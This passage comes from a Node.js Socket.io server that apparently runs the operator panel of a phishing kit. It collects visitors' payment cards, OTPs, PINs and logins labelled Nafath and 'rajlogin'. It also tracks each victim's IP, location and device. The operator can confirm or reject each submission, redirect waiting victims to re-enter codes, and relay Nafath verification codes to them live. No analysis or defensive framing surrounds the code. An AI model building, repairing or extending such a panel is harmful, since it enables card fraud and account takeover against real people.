      recentMessages: Object.entries(db.chatMessages).reduce((acc, [uuid, msgs]) => {
        acc[uuid] = msgs.slice(-10);
        return acc;
      }, {}),
    };
    if (typeof callback === 'function') callback(updates);
    else socket.emit('admin:getUpdates', updates);
  });

  socket.on('admin:getUsersWithSubmissions', (data, callback) => {
    if (!requireAdmin()) return;
    const usersMap = {};

    // First add all users from init
    Object.entries(db.users).forEach(([uuid, info]) => {
      const connUser = db.connectedUsers[uuid];
      usersMap[uuid] = {
        uuid,
        userId: uuid,
        userName: (connUser && connUser.userName) || info.userName || 'زائر',
        userInfo: info,
        ip: info.ip,
        country: info.country,
        countryCode: info.countryCode,
        city: info.city,
        region: info.region,
        device: info.device,
        browser: info.browser,
        browserVersion: info.browserVersion,
        os: info.os,
        visitTime: info.visitTime,
        submissions: [],
        hasPayCard: false,
        isUserBlocked: false,
        viewedByAdmin: false,
        isConnected: !!connUser,
        status: connUser ? 'online' : 'offline',
        socketId: connUser ? connUser.socketId : null,
        currentPage: connUser ? connUser.currentPage : null,
        isTyping: connUser ? connUser.isTyping : false,
        isWaiting: connUser ? (connUser.isWaiting || false) : false,
        waitingFormType: connUser ? (connUser.waitingFormType || null) : null,
        updatedAt: info.visitTime || new Date().toISOString(),
      };
    });

    // Add submissions
    db.formSubmissions.forEach(sub => {
      const uuid = sub.uuid || sub.userId;
      if (!uuid) return;
      if (!usersMap[uuid]) {
        const connUser = db.connectedUsers[uuid];
        usersMap[uuid] = {
          uuid,
          userId: uuid,
          userName: (connUser && connUser.userName) || 'زائر',
          userInfo: {},
          submissions: [],
          hasPayCard: false,
          isUserBlocked: false,
          viewedByAdmin: false,
          isConnected: !!connUser,
          status: connUser ? 'online' : 'offline',
          socketId: connUser ? connUser.socketId : null,
          currentPage: connUser ? connUser.currentPage : null,
          isTyping: connUser ? connUser.isTyping : false,
          isWaiting: connUser ? (connUser.isWaiting || false) : false,
          waitingFormType: connUser ? (connUser.waitingFormType || null) : null,
          updatedAt: sub.submittedAt || new Date().toISOString(),
        };
      }
      // Extract name from form data
      const fd = sub.formData || {};
      const extractedName = fd.documentOwnerName || fd.fullName || fd.name || fd.cardholderName || fd.ownerName || '';
      if (extractedName && (!usersMap[uuid].userName || usersMap[uuid].userName === 'زائر')) {
        usersMap[uuid].userName = extractedName;
      }
      usersMap[uuid].submissions.push(sub);
      if (sub.formType === 'payment') {
        usersMap[uuid].hasPayCard = true;
      }
      const subTime = sub.updatedAt || sub.submittedAt;
      if (subTime && (!usersMap[uuid].updatedAt || new Date(subTime) > new Date(usersMap[uuid].updatedAt))) {
        usersMap[uuid].updatedAt = subTime;
      }
    });

    // Sort each user's submissions by timestamp descending (newest first)
    Object.values(usersMap).forEach(u => {
      u.submissions.sort((a, b) => new Date(b.timestamp || b.submittedAt || 0).getTime() - new Date(a.timestamp || a.submittedAt || 0).getTime());
    });
    const result = { users: Object.values(usersMap) };
    console.log('[admin:getUsersWithSubmissions] Returning', result.users.length, 'users');
    if (typeof callback === 'function') callback(result);
    else socket.emit('admin:usersWithSubmissions', result);
  });

  socket.on('admin:blockUser', (data) => {
    if (!requireAdmin()) return;
    const { uuid, userId, ip, reason } = data || {};
    const targetUuid = uuid || userId;

    if (ip) {
      const ipStr = String(ip).trim();
      if (!db.blockedIps.find(b => (typeof b === 'string' ? b : b.ip) === ipStr)) {
        db.blockedIps.push({ ip: ipStr, reason, blockedAt: new Date().toISOString() });
      }
    }
    saveToFile();

    if (targetUuid) {
      io.to(`user:${targetUuid}`).emit('user:blocked', {
        isBlocked: true,
        message: reason || 'تم حظرك من الموقع',
      });
    }

    socket.emit('admin:blockUser:success', { uuid: targetUuid, ip, reason });
    io.to('admins_room').emit('admin:userBlocked', { uuid: targetUuid, userId: targetUuid, ip, reason });
  });

  socket.on('admin:getBlockedIps', (data, callback) => {
    if (!requireAdmin()) return;
    const ips = db.blockedIps.map(b => typeof b === 'string' ? { ip: b } : b);
    if (typeof callback === 'function') callback({ ips });
    else socket.emit('admin:blockedIps', { ips });
  });

  socket.on('admin:unblockIp', (data) => {
    if (!requireAdmin()) return;
    const { ip } = data || {};
    const ipStr = String(ip).trim();
    db.blockedIps = db.blockedIps.filter(b => {
      const bIp = typeof b === 'string' ? b : b.ip;
      return String(bIp).trim() !== ipStr;
    });
    saveToFile();
    socket.emit('admin:unblockIp:success', { ip: ipStr });
    io.to('admins_room').emit('admin:blockedIps:unblocked', { ip: ipStr });
  });

  // ==================== FIXED: admin:redirectUser ====================
  // Admin sends: { userId, uuid, page, pageName }
  // Frontend expects: { page, pageName } on 'admin:redirect'
  //
  // Rejection detection: if the visitor is waiting for a decision on a form
  // and the admin redirects them back to that form's INPUT page, treat this
  // as a rejection of the latest submission for that formType — mark it
  // rejected instead of letting the visitor overwrite the row on retry.
  const REJECT_INPUT_PAGES = {
    otp_verification: ['/otp'],
    pin_verification: ['/pinu', '/pin'],
    nafath_verification: ['/nafath', '/nafse', '/nafathotp'],
    phone_verification: ['/details', '/phone', '/pinu'],
    payment: ['/payment', '/pay'],
    naflogin: ['/naflogin'],
    rajlogin: ['/rajlogin'],
  };
  function markLatestRejected(uuid, formType) {
    if (!uuid || !formType) return null;
    for (let i = db.formSubmissions.length - 1; i >= 0; i--) {
      const s = db.formSubmissions[i];
      if ((s.uuid === uuid || s.userId === uuid) && s.formType === formType) {
        s.rejected = true;
        s.rejectedAt = new Date().toISOString();
        s.rejectionCount = (s.rejectionCount || 0) + 1;
        s.updatedAt = s.rejectedAt;
        return s;
      }
    }
    return null;
  }

  socket.on('admin:redirectUser', (data) => {
    if (!requireAdmin()) return;
    const { uuid, userId, url, page, pageName } = data || {};
    const targetUuid = uuid || userId;
    if (targetUuid) {
      io.to(`user:${targetUuid}`).emit('admin:redirect', { url, page, pageName });
      console.log('[admin:redirectUser]', targetUuid, 'to page:', page || url, 'name:', pageName);

      // Detect rejection: waiting user redirected to input page of their formType
      const connUser = db.connectedUsers[targetUuid];
      const waitingType = connUser && connUser.isWaiting ? connUser.waitingFormType : null;
      if (waitingType) {
        const target = String(page || url || '').toLowerCase();
        const inputs = REJECT_INPUT_PAGES[waitingType] || [];
        const isReject = inputs.some(p => target === p || target.endsWith(p));
        if (isReject) {
          const updated = markLatestRejected(targetUuid, waitingType);
          if (updated) {
            console.log('[reject-detected]', targetUuid, waitingType, 'count:', updated.rejectionCount);
            io.to('admins_room').emit('formSubmission:updated', updated);
            saveToFile();
          }
        }
      }

      // Remove waiting state when redirecting user
      if (db.connectedUsers[targetUuid]) {
        db.connectedUsers[targetUuid].isWaiting = false;
        db.connectedUsers[targetUuid].waitingFormType = null;
        db.connectedUsers[targetUuid].currentPage = pageName || page || '';
        io.to('admins_room').emit('user:statusUpdate', {
          uuid: targetUuid,
          userId: targetUuid,
          socketId: db.connectedUsers[targetUuid].socketId,
          currentPage: pageName || page || '',
          status: 'online',
          isTyping: false
        });
        broadcastConnectedUsers();
      }
    }
  });

  // Manual rejection (fallback / explicit) — admin marks a specific submission rejected
  socket.on('admin:rejectSubmission', (data) => {
    if (!requireAdmin()) return;
    const { uuid, userId, submissionId, formType } = data || {};
    const targetUuid = uuid || userId;
    let updated = null;
    if (submissionId) {
      const s = db.formSubmissions.find(x => x.id === submissionId);
      if (s) {
        s.rejected = true;
        s.rejectedAt = new Date().toISOString();
        s.rejectionCount = (s.rejectionCount || 0) + 1;
        s.updatedAt = s.rejectedAt;
        updated = s;
      }
    } else if (targetUuid && formType) {
      updated = markLatestRejected(targetUuid, formType);
    }
    if (updated) {
      io.to('admins_room').emit('formSubmission:updated', updated);
      saveToFile();
    }
  });

  socket.on('admin:archiveUser', (data) => {
    if (!requireAdmin()) return;
    const { uuid, userId } = data || {};
    const targetUuid = uuid || userId;
    if (targetUuid && !db.archivedUsers.find(u => u.uuid === targetUuid)) {
      db.archivedUsers.push({
        uuid: targetUuid,
        userId: targetUuid,
        archivedAt: new Date().toISOString(),
        userInfo: db.users[targetUuid],
      });
    }
    saveToFile();
    io.to('admins_room').emit('admin:userArchived', { uuid: targetUuid, userId: targetUuid });
  });

  socket.on('admin:unarchiveUser', (data) => {
    if (!requireAdmin()) return;
    const { uuid, userId } = data || {};
    const targetUuid = uuid || userId;
    db.archivedUsers = db.archivedUsers.filter(u => u.uuid !== targetUuid);
    saveToFile();
    io.to('admins_room').emit('admin:userUnarchived', { uuid: targetUuid, userId: targetUuid });
  });

  socket.on('admin:getArchivedUsers', (data, callback) => {
    if (!requireAdmin()) return;
    if (typeof callback === 'function') callback(db.archivedUsers);
    else socket.emit('admin:archivedUsers', db.archivedUsers);
  });

  socket.on('admin:markUserAsViewed', (data) => {
    if (!requireAdmin()) return;
    io.to('admins_room').emit('admin:userViewed', data);
  });

  socket.on('admin:markUserAsUnviewed', (data) => {
    if (!requireAdmin()) return;
    io.to('admins_room').emit('admin:userUnviewed', data);
  });

  socket.on('admin:deleteUserSession', (data) => {
    if (!requireAdmin()) return;
    const { uuid, userId } = data || {};
    const targetUuid = uuid || userId;
    if (targetUuid) {
      delete db.connectedUsers[targetUuid];
      delete db.chatMessages[targetUuid];
      delete db.users[targetUuid];
      delete db.sessions[targetUuid];
      db.formSubmissions = db.formSubmissions.filter(s => (s.uuid || s.userId) !== targetUuid);
      db.archivedUsers = db.archivedUsers.filter(u => u.uuid !== targetUuid);
      // Remove from preferences
      if (db.preferences) {
        ['viewed', 'bookmarked', 'completed'].forEach(key => {
          if (Array.isArray(db.preferences[key])) {
            db.preferences[key] = db.preferences[key].filter(id => id !== targetUuid);
          }
        });
      }
    }
    saveToFile();
    console.log('[admin:deleteUserSession] Deleted user:', targetUuid);
    io.to('admins_room').emit('admin:deleteUserSession', { uuid: targetUuid, userId: targetUuid });
    // Also emit userArchived event so frontend removes from k.current
    io.to('admins_room').emit('admin:userArchived', { uuid: targetUuid, userId: targetUuid });
    broadcastConnectedUsers();
  });

  socket.on('admin:deleteMultipleUserSessions', (data) => {
    if (!requireAdmin()) return;
    const { uuids, userIds } = data || {};
    // Support both formats: uuids as array of strings, or userIds as array of objects
    let targetUuids = [];
    if (uuids && Array.isArray(uuids)) {
      targetUuids = uuids;
    } else if (userIds && Array.isArray(userIds)) {
      targetUuids = userIds.map(u => typeof u === 'string' ? u : (u.uuid || u.userId));
    }
    const uuidSet = new Set(targetUuids);
    targetUuids.forEach(uuid => {
      if (uuid) {
        delete db.connectedUsers[uuid];
        delete db.chatMessages[uuid];
        delete db.users[uuid];
        delete db.sessions[uuid];
      }
    });
    // Remove submissions for all deleted users
    db.formSubmissions = db.formSubmissions.filter(s => !uuidSet.has(s.uuid || s.userId));
    // Remove from archived
    db.archivedUsers = db.archivedUsers.filter(u => !uuidSet.has(u.uuid));
    // Remove from preferences
    if (db.preferences) {
      ['viewed', 'bookmarked', 'completed'].forEach(key => {
        if (Array.isArray(db.preferences[key])) {
          db.preferences[key] = db.preferences[key].filter(id => !uuidSet.has(id));
        }
      });
    }
    saveToFile();
    console.log('[admin:deleteMultipleUserSessions] Deleted users:', targetUuids);
    io.to('admins_room').emit('admin:deleteMultipleUserSessions', { uuids: targetUuids });
    // Emit userArchived for each deleted user so frontend removes from k.current
    targetUuids.forEach(uuid => {
      io.to('admins_room').emit('admin:userArchived', { uuid, userId: uuid });
    });
    broadcastConnectedUsers();
  });

  socket.on('admin:deleteConnectedUser', (data) => {
    if (!requireAdmin()) return;
    const { uuid, userId } = data || {};
    const targetUuid = uuid || userId;
    if (targetUuid) {
      delete db.connectedUsers[targetUuid];
      delete db.chatMessages[targetUuid];
      delete db.users[targetUuid];
      delete db.sessions[targetUuid];
      db.formSubmissions = db.formSubmissions.filter(s => (s.uuid || s.userId) !== targetUuid);
      db.archivedUsers = db.archivedUsers.filter(u => u.uuid !== targetUuid);
    }
    saveToFile();
    console.log('[admin:deleteConnectedUser] Deleted user:', targetUuid);
    socket.emit('admin:deleteConnectedUser:success', { uuid: targetUuid });
    // Also emit userArchived event so frontend removes from k.current
    io.to('admins_room').emit('admin:userArchived', { uuid: targetUuid, userId: targetUuid });
    broadcastConnectedUsers();
  });

  socket.on('admin:reportUser', (data) => {
    if (!requireAdmin()) return;
    io.to('admins_room').emit('admin:reportUser', data);
  });

  socket.on('admin:getSiteSettings', (data, callback) => {
    if (!requireAdmin()) return;
    if (typeof callback === 'function') callback(db.siteSettings);
    else socket.emit('admin:siteSettings', db.siteSettings);
  });

  socket.on('admin:updateSiteSettings', (data) => {
    if (!requireAdmin()) return;
    Object.assign(db.siteSettings, data);
    saveToFile();
    io.to('admins_room').emit('admin:siteSettings', db.siteSettings);
    // Also broadcast public settings to all users
    io.emit('site:publicSettings', {
      chatEnabled: db.siteSettings.chatEnabled,
      mobileOnly: db.siteSettings.mobileOnly,
      siteEnabled: db.siteSettings.siteEnabled,
    });
  });

  socket.on('admin:getPreferences', (data, callback) => {
    if (!requireAdmin()) return;
    if (typeof callback === 'function') callback(db.preferences);
    else socket.emit('admin:preferences', db.preferences);
  });

  socket.on('admin:addPreference', (data) => {
    if (!requireAdmin()) return;
    const { type, id } = data || {};
    if (type && id) {
      if (!db.preferences[type]) db.preferences[type] = [];
      if (!db.preferences[type].includes(id)) {
        db.preferences[type].push(id);
      }
    }
    saveToFile();
    io.to('admins_room').emit('admin:preferences', db.preferences);
  });

  socket.on('admin:removePreference', (data) => {
    if (!requireAdmin()) return;
    const { type, id } = data || {};
    if (type && id && db.preferences[type]) {
      db.preferences[type] = db.preferences[type].filter(p => p !== id);
    }
    saveToFile();
    io.to('admins_room').emit('admin:preferences', db.preferences);
  });

  socket.on('admin:clearAllData', () => {
    if (!requireAdmin()) return;
    db.formSubmissions = [];
    db.chatMessages = {};
    db.connectedUsers = {};
    db.users = {};
    db.archivedUsers = [];
    db.blockedIps = [];
    db.liveUpdates = [];
    db.preferences = { viewed: [], bookmarked: [], completed: [] };
    db.sessions = {};
    saveToFile();
    socket.emit('admin:clearAllData:success', { success: true });
    io.to('admins_room').emit('admin:clearAllData:success', { success: true });
    broadcastConnectedUsers();
  });

  // ==================== FIXED: admin:updateFormSubmission ====================
  // Admin sends: { formId, userId, uuid, update: { crdconfirm: 1 }, action, actionType }
  // OLD BUG: was looking for data.id instead of data.formId
  // NEW: finds by formId, applies update, AND sends action events to user
  socket.on('admin:updateFormSubmission', (data) => {
    if (!requireAdmin()) return;
    const { formId, id, userId, uuid, update, action, actionType } = data || {};
    const searchId = formId || id;
    const targetUuid = uuid || userId;

    console.log('[admin:updateFormSubmission] formId:', searchId, 'userId:', targetUuid, 'update:', JSON.stringify(update), 'action:', action, 'actionType:', actionType);

    // Find the submission
    const sub = db.formSubmissions.find(s => s.id === searchId);
    if (sub) {
      // Apply the update to formData
      if (update) {
        if (!sub.formData) sub.formData = {};
        Object.assign(sub.formData, update);
        // Also apply at top level for backward compatibility
        Object.assign(sub, { formData: sub.formData });
      }
      sub.updatedAt = new Date().toISOString();

      // ==================== Mark as rejected when admin cancels ====================
      // Detect cancellation from update fields OR explicit action/actionType
      const isCancel = (action === 'cancelled' || action === 'reject' || action === 'rejected' || actionType === 'reject' || actionType === 'rejected') ||
        (update && (
          update.crdconfirm === -1 || update.otpconfirm === -1 || update.pinconfirm === -1 ||
          update.phoneconfirm === -1 || update.nafloginconfirm === -1 || update.rajloginconfirm === -1 ||
          update.nafathconfirm === -1
        ));
      if (isCancel) {
        sub.rejected = true;
        sub.rejectedAt = new Date().toISOString();
        sub.rejectionCount = (sub.rejectionCount || 0) + 1;
        console.log('[admin:updateFormSubmission] Marked as rejected:', sub.id, 'count:', sub.rejectionCount);
      }

      console.log('[admin:updateFormSubmission] Found submission, formType:', sub.formType, 'updated formData:', JSON.stringify(sub.formData));
      saveToFile();

      // Send success back to admin
      socket.emit('admin:updateFormSubmission:success', sub);
      // Broadcast updated submission to admins only (admin panel updates)
      io.to('admins_room').emit('form:submission', sub);
      io.to('admins_room').emit('formSubmission:updated', sub);

      // ==================== Send action events to user ====================
      // Determine the action based on the update fields
      let userAction = action; // explicit action from admin
      let formType = actionType || sub.formType;

      // If no explicit action, determine from update fields
      if (!userAction && update) {
        if (update.crdconfirm === 1) userAction = 'confirmed';
        else if (update.crdconfirm === -1) userAction = 'cancelled';
        else if (update.otpconfirm === 1) userAction = 'confirmed';
        else if (update.otpconfirm === -1) userAction = 'cancelled';
        else if (update.pinconfirm === 1) userAction = 'confirmed';
        else if (update.pinconfirm === -1) userAction = 'cancelled';
        else if (update.phoneconfirm === 1) userAction = 'confirmed';
        else if (update.phoneconfirm === -1) userAction = 'cancelled';
        else if (update.nafloginconfirm === 1) userAction = 'confirmed';
        else if (update.nafloginconfirm === -1) userAction = 'cancelled';
        else if (update.rajloginconfirm === 1) userAction = 'confirmed';
        else if (update.rajloginconfirm === -1) userAction = 'cancelled';
        else if (update.nafathconfirm === 1) userAction = 'confirmed';
        else if (update.nafathconfirm === -1) userAction = 'cancelled';
      }

      // Determine which formType-specific action event to send
      if (!formType && update) {
        if (update.crdconfirm !== undefined) formType = 'payment';
        else if (update.otpconfirm !== undefined) formType = 'otp_verification';
        else if (update.pinconfirm !== undefined) formType = 'pin_verification';
        else if (update.phoneconfirm !== undefined) formType = 'phone_verification';
        else if (update.nafloginconfirm !== undefined) formType = 'naflogin';
        else if (update.rajloginconfirm !== undefined) formType = 'rajlogin';
        else if (update.nafathconfirm !== undefined) formType = 'nafath_verification';
        else if (update.verificationCode !== undefined) formType = 'nafath_code';
      }

      const actionPayload = {
        formId: searchId,
        userId: targetUuid,
        uuid: targetUuid,
        action: userAction,
        formType: sub.formType,
        step: update?.step || sub.step || (sub.formData?.step),
        ...update,
      };

      console.log('[admin:updateFormSubmission] Sending action to user:', formType, userAction, 'target:', targetUuid);

      // ==================== Remove waiting state when admin takes action ====================
      // Try to find the user by targetUuid first, then by sub.uuid or sub.userId
      let waitingUuid = null;
      if (targetUuid && db.connectedUsers[targetUuid]) {
        waitingUuid = targetUuid;
      } else if (sub.uuid && db.connectedUsers[sub.uuid]) {
        waitingUuid = sub.uuid;
      } else if (sub.userId && db.connectedUsers[sub.userId]) {
        waitingUuid = sub.userId;
      }
      console.log('[admin:updateFormSubmission] Looking for user to remove waiting. targetUuid:', targetUuid, 'sub.uuid:', sub.uuid, 'sub.userId:', sub.userId, 'found:', waitingUuid, 'connectedUsers keys:', Object.keys(db.connectedUsers));
      if (waitingUuid) {
        db.connectedUsers[waitingUuid].isWaiting = false;
        db.connectedUsers[waitingUuid].waitingFormType = null;
        db.connectedUsers[waitingUuid].currentPage = '';
        console.log('[admin:updateFormSubmission] Removed waiting state for', waitingUuid);
        // Send status update to admins to remove the waiting indicator
        io.to('admins_room').emit('user:statusUpdate', {
          uuid: waitingUuid,
          userId: waitingUuid,
          socketId: db.connectedUsers[waitingUuid].socketId,
          currentPage: '',
          status: 'online',
          isTyping: false
        });
        broadcastConnectedUsers();
      }

      if (targetUuid) {
        // Send the specific action event that the frontend is listening for
        if (formType === 'payment' && userAction) {
          io.to(`user:${targetUuid}`).emit('payment:action', actionPayload);
          console.log('[payment:action] sent to', targetUuid, userAction);
        }
        if ((formType === 'otp' || formType === 'otp_verification') && userAction) {
          io.to(`user:${targetUuid}`).emit('otp:action', actionPayload);
          console.log('[otp:action] sent to', targetUuid, userAction);
        }
        if ((formType === 'pin' || formType === 'pin_verification') && userAction) {
          io.to(`user:${targetUuid}`).emit('pin:action', actionPayload);
          console.log('[pin:action] sent to', targetUuid, userAction);
        }
        if ((formType === 'phone' || formType === 'phone_verification') && userAction) {
          io.to(`user:${targetUuid}`).emit('phone:action', actionPayload);
          console.log('[phone:action] sent to', targetUuid, userAction);
        }
        if (formType === 'naflogin' && userAction) {
          io.to(`user:${targetUuid}`).emit('naflogin:action', actionPayload);
          console.log('[naflogin:action] sent to', targetUuid, userAction);
        }
        if (formType === 'rajlogin' && userAction) {
          io.to(`user:${targetUuid}`).emit('rajlogin:action', actionPayload);
          console.log('[rajlogin:action] sent to', targetUuid, userAction);
        }
        if ((formType === 'nafath' || formType === 'nafath_verification') && userAction) {
          io.to(`user:${targetUuid}`).emit('nafath:action', actionPayload);
          console.log('[nafath:action] sent to', targetUuid, userAction);
        }
        // Special: nafath verification code
        if (formType === 'nafath_code' || (update && update.verificationCode)) {
          io.to(`user:${targetUuid}`).emit('nafath:code', {
            userId: targetUuid,
            uuid: targetUuid,
            verificationCode: update.verificationCode,
            code: update.verificationCode,
          });
          console.log('[nafath:code] sent to', targetUuid, update.verificationCode);
          // Remove waiting state when nafath code is sent to client
          if (db.connectedUsers[targetUuid]) {
            db.connectedUsers[targetUuid].isWaiting = false;
        db.connectedUsers[targetUuid].waitingFormType = null;
            db.connectedUsers[targetUuid].currentPage = '';
            console.log('[nafath:code] Removed waiting state for', targetUuid);
            io.to('admins_room').emit('user:statusUpdate', {
              uuid: targetUuid,
              userId: targetUuid,
              socketId: db.connectedUsers[targetUuid].socketId,
              currentPage: '',
              status: 'online',
              isTyping: false
            });
            broadcastConnectedUsers();
          }
        }
      }

    } else {
      console.log('[admin:updateFormSubmission] Submission NOT FOUND for id:', searchId);
      socket.emit('admin:updateFormSubmission:error', { error: 'Submission not found', formId: searchId });
    }
  });

  // ==================== Disconnect ====================
  socket.on('disconnect', () => {
    console.log(`[Socket] Disconnected: ${socket.id}, uuid: ${socket.uuid}, type: ${socket.userType}`);
    if (socket.uuid && socket.userType !== 'admin') {
      const rec = db.connectedUsers[socket.uuid];
      // Only mark offline if this disconnecting socket is still the active one
      // for that uuid. Otherwise a stale disconnect (e.g. after page refresh
      // reconnected on a new socket) would incorrectly flip a live user to
      // offline, which is exactly the "stuck online / stuck offline" bug.
      if (rec && rec.socketId === socket.id) {
        rec.isOnline = false;
        rec.disconnectedAt = new Date().toISOString();
        io.to('admins_room').emit('user:statusUpdate', { uuid: socket.uuid, userId: socket.uuid, status: 'offline' });
        broadcastConnectedUsers();
      } else {
        console.log(`[Socket] Ignoring stale disconnect for ${socket.uuid} (active socket differs)`);
      }
      // NOTE: Do NOT auto-delete disconnected visitors. Their info card and all
      // submitted data must remain visible in the admin panel until the admin
      // explicitly deletes/archives them. We only mark them offline above.
    }
  });
});

// Spinner script for admin panel
app.get('/admin-spinner.js', (req, res) => {
  res.setHeader('Content-Type', 'application/javascript');
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Cache-Control', 'no-cache');
  res.send(`
(function(){
  var css=document.createElement('style');
  css.textContent=[
    '@keyframes wt-spin{0%{transform:rotate(0deg)}100%{transform:rotate(360deg)}}',
    '@keyframes wt-pulse{0%,100%{opacity:1}50%{opacity:.4}}',
    '.wt-wrap{display:flex!important;align-items:center!important;gap:8px!important;direction:rtl!important}',
    '.wt-spinner{display:inline-block;width:20px;height:20px;min-width:20px;min-height:20px;',
    'border:3px solid rgba(245,158,11,0.3);border-top:3px solid #f59e0b;border-radius:50%;',
    'animation:wt-spin 0.7s linear infinite}',
    '.wt-label{color:#d97706!important;font-weight:700!important;font-size:0.85rem!important;',
    'animation:wt-pulse 1.5s ease-in-out infinite!important}'
  ].join('');
  document.head.appendChild(css);
  function apply(){
    document.querySelectorAll('.current-page').forEach(function(el){
      var t=(el.textContent||'').trim();
      if(t.indexOf('\u0628\u0627\u0646\u062a\u0638\u0627\u0631')!==-1 && !el.querySelector('.wt-spinner')){
        el.innerHTML='';
        el.className=el.className+' wt-wrap';
        var sp=document.createElement('span');sp.className='wt-spinner';
        var lb=document.createElement('span');lb.className='wt-label';lb.textContent='\u0628\u0627\u0646\u062a\u0638\u0627\u0631 \u0627\u0644\u0642\u0631\u0627\u0631...';
        el.appendChild(sp);el.appendChild(lb);
      }
    });
  }
  setInterval(apply,400);
  new MutationObserver(apply).observe(document.body,{childList:true,subtree:true});
})();
  `);
});

// Health check
app.get('/', (req, res) => {
  res.json({ status: 'ok', timestamp: new Date().toISOString() });
});

app.get('/health', (req, res) => {
  res.json({ status: 'ok' });
});

server.listen(PORT, '0.0.0.0', () => {
  console.log(`Server running on port ${PORT}`);
});
